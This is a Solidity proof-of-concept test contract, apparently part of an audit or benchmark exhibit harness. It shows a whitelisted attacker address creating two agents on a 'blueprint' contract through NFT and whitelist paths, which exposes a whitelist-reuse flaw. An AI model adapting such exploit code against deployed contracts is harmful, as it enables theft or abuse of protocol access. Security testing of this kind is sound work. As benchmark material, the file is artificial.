// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L04_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal attacker = address(0xBEEF);
    bytes32 internal constant P1 = bytes32(uint256(1));
    bytes32 internal constant P2 = bytes32(uint256(2));
    string internal constant PROPOSAL = "proposal";
    string internal constant URL = "https://app.crestal.network";

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attacker);
        _protocol(address(blueprint));
        _setup();

        bytes memory data1 = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            P1,
            PROPOSAL,
            address(0),
            URL,
            uint256(1)
        );
        vm.prank(attacker);
        bool ok1 = _bypass("whitelistedCreatesAgentViaNFT", address(blueprint), data1);
        assertTrue(ok1, "createAgentWithNFT failed");
        assertEq(uint256(blueprint.whitelistUsers(attacker)), 1, "whitelist status changed");

        bytes memory data2 = abi.encodeWithSignature(
            "createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)",
            P2,
            PROPOSAL,
            address(0),
            URL,
            uint256(2)
        );
        vm.prank(attacker);
        bool ok2 = _bypass("whitelistedCreatesSecondAgent", address(blueprint), data2);
        assertTrue(ok2, "second agent creation failed");
        assertEq(uint256(blueprint.whitelistUsers(attacker)), 2, "whitelist status not pickup");
        assertEq(blueprint.getLatestUserProjectID(attacker), P2, "second project not set");
    }
}
